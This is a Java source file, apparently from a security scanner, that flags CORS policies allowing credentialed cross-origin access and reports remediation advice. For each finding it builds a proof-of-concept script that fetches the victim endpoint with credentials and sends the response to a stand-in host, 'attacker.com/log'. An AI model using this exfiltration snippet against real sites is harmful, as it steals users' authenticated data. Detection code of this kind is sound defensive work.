package com.roletrace.invariants.builtin;

import com.roletrace.core.model.*;
import com.roletrace.graph.FlowGraph;
import com.roletrace.invariants.Invariant;
import com.roletrace.tracker.TokenLifecycleTracker;

import java.util.*;

/**
 * INVARIANT: Cross-Origin Resource Sharing (CORS) configurations must not permit arbitrary
 * origins or "null" origins to access sensitive authenticated endpoints with user credentials.
 *
 * <p>Violations include:</p>
 * <ul>
 *   <li>{@code Access-Control-Allow-Origin: *} combined with {@code Access-Control-Allow-Credentials: true}</li>
 *   <li>{@code Access-Control-Allow-Origin: null} combined with {@code Access-Control-Allow-Credentials: true}</li>
 *   <li>Arbitrary/attacker-controlled {@code Origin} reflection accompanied by {@code Access-Control-Allow-Credentials: true}</li>
 * </ul>
 */
public final class CorsMisconfigurationInvariant implements Invariant {

    @Override public String id() { return "ROLETRACE-CORS-CREDENTIAL-LEAK"; }
    @Override public String title() { return "CORS Misconfiguration: Overly Permissive Access-Control with Credentials"; }
    @Override public String cwe() { return "CWE-942: Permissive Cross-Domain Policy with Untrusted Domains"; }
    @Override public String owaspCategory() { return "OWASP Top 10 A05:2021 - Security Misconfiguration"; }

    @Override
    public List<Finding> evaluate(FlowGraph graph, TokenLifecycleTracker tracker) {
        List<Finding> findings = new ArrayList<>();
        Set<String> checkedEndpoints = new HashSet<>();

        for (AuthEvent event : graph.eventLog()) {
            HttpExchange ex = event.exchange();
            String path = ex.path();
            if (path == null || path.isBlank()) continue;
            if (checkedEndpoints.contains(path)) continue;

            String acao = ex.responseHeader("Access-Control-Allow-Origin");
            if (acao == null || acao.isBlank()) continue;
            String acac = ex.responseHeader("Access-Control-Allow-Credentials");
            boolean credsAllowed = "true".equalsIgnoreCase(acac != null ? acac.trim() : "");

            String originReq = ex.requestHeader("Origin");
            String host = ex.host();
            String hLower = host != null ? host.toLowerCase() : "";
            if (hLower.contains("collector") || hLower.contains("telemetry") || hLower.contains("analytics")
                    || hLower.contains("datadog") || hLower.contains("sentry") || path.contains("/collect")) {
                continue;
            }

            boolean isWildcardWithCreds = "*".equals(acao.trim()) && credsAllowed;
            boolean isNullOriginWithCreds = "null".equalsIgnoreCase(acao.trim()) && credsAllowed;
            boolean isReflectedUntrustedOrigin = credsAllowed && originReq != null && !originReq.isBlank()
                    && !isNullOriginWithCreds
                    && acao.trim().equalsIgnoreCase(originReq.trim())
                    && isUntrustedOrigin(originReq, host);

            if (isWildcardWithCreds || isNullOriginWithCreds || isReflectedUntrustedOrigin) {
                checkedEndpoints.add(path);
                String subType = isReflectedUntrustedOrigin
                    ? "Arbitrary Reflection of Untrusted Origin ('" + originReq + "') with Credentials"
                    : (isNullOriginWithCreds
                        ? "Trust of 'null' Origin with Credentials ('true')"
                        : "Wildcard Origin ('*') with Credentials ('true')");

                // CORS with credentials (arbitrary origin, null origin, or wildcard) allows cross-origin data exposure
                Severity sev = Severity.CRITICAL;

                String poc = "<!-- Exploit PoC: Save as exploit.html on an attacker host -->\n"
                    + "<script>\n"
                    + "  fetch(\"" + (ex.url() != null && !ex.url().isBlank() ? ex.url() : "http://" + host + path) + "\", {\n"
                    + "    method: \"" + ex.method() + "\",\n"
                    + "    credentials: \"include\"\n"
                    + "  })\n"
                    + "  .then(response => response.text())\n"
                    + "  .then(data => {\n"
                    + "    // Exfiltrate authenticated victim data:\n"
                    + "    navigator.sendBeacon(\"https://attacker.com/log\", data);\n"
                    + "  });\n"
                    + "</script>";

                List<Evidence> evidence = new ArrayList<>();
                evidence.add(new Evidence(
                    "Overly permissive CORS policy detected on " + ex.method() + " " + path + ": " + subType,
                    ex,
                    "Access-Control-Allow-Origin: " + acao + "\nAccess-Control-Allow-Credentials: " + acac
                ));

                findings.add(new Finding(
                    id(),
                    title() + " (" + subType + ")",
                    "The endpoint '" + path + "' returned an overly permissive Cross-Origin Resource Sharing (CORS) policy: "
                        + subType + ". Attackers hosting a malicious website can trigger authenticated cross-origin requests "
                        + "via victim browsers and silently exfiltrate private session data, personal information, or API responses.",
                    sev,
                    Confidence.CONFIRMED,
                    graph.actorId(),
                    event.resultingState(),
                    evidence,
                    cwe(),
                    owaspCategory(),
                    "Implement a strict whitelist of trusted domain origins. Never dynamically reflect untrusted Origin headers "
                        + "when Access-Control-Allow-Credentials is true, and avoid accepting 'null' as a trusted origin."
                ));
            }
        }
        return findings;
    }

    private static boolean isUntrustedOrigin(String originReq, String targetHost) {
        if (originReq == null || originReq.isBlank() || targetHost == null || targetHost.isBlank()) {
            return false;
        }
        String cleanOrigin = originReq.trim().toLowerCase();
        if (cleanOrigin.equals("null")) return false; // Handled separately
        // Browser extensions (chrome-extension://, moz-extension://) are client-side integrations, not remote attacker websites
        if (cleanOrigin.startsWith("chrome-extension://") || cleanOrigin.startsWith("moz-extension://")) {
            return false;
        }

        String originHost = cleanOrigin;
        if (originHost.contains("://")) {
            originHost = originHost.substring(originHost.indexOf("://") + 3);
        }
        if (originHost.contains("/")) {
            originHost = originHost.substring(0, originHost.indexOf('/'));
        }
        if (originHost.contains(":")) {
            originHost = originHost.substring(0, originHost.indexOf(':'));
        }

        String host = targetHost.trim().toLowerCase();
        if (host.contains(":")) {
            host = host.substring(0, host.indexOf(':'));
        }

        if (originHost.equalsIgnoreCase(host)) return false;
        if (originHost.equals("localhost") || originHost.equals("127.0.0.1")) return false;

        // Check registrable root domain match: e.g. x.com and api.x.com
        String rootTarget = getRootDomain(host);
        String rootOrigin = getRootDomain(originHost);
        if (!rootTarget.isBlank() && rootTarget.equalsIgnoreCase(rootOrigin)) {
            return false; // Same organization/parent domain (e.g. x.com and api.x.com)
        }

        return true;
    }

    private static String getRootDomain(String hostname) {
        if (hostname == null || hostname.isBlank()) return "";
        String[] parts = hostname.split("\\.");
        if (parts.length <= 1) return hostname;
        if (parts.length == 2) return hostname;
        int len = parts.length;
        if (parts[len - 2].length() <= 3 && (parts[len - 1].length() <= 2 || parts[len - 2].equals("com") || parts[len - 2].equals("co") || parts[len - 2].equals("gov") || parts[len - 2].equals("edu")) && parts.length >= 3) {
            return parts[len - 3] + "." + parts[len - 2] + "." + parts[len - 1];
        }
        return parts[len - 2] + "." + parts[len - 1];
    }
}
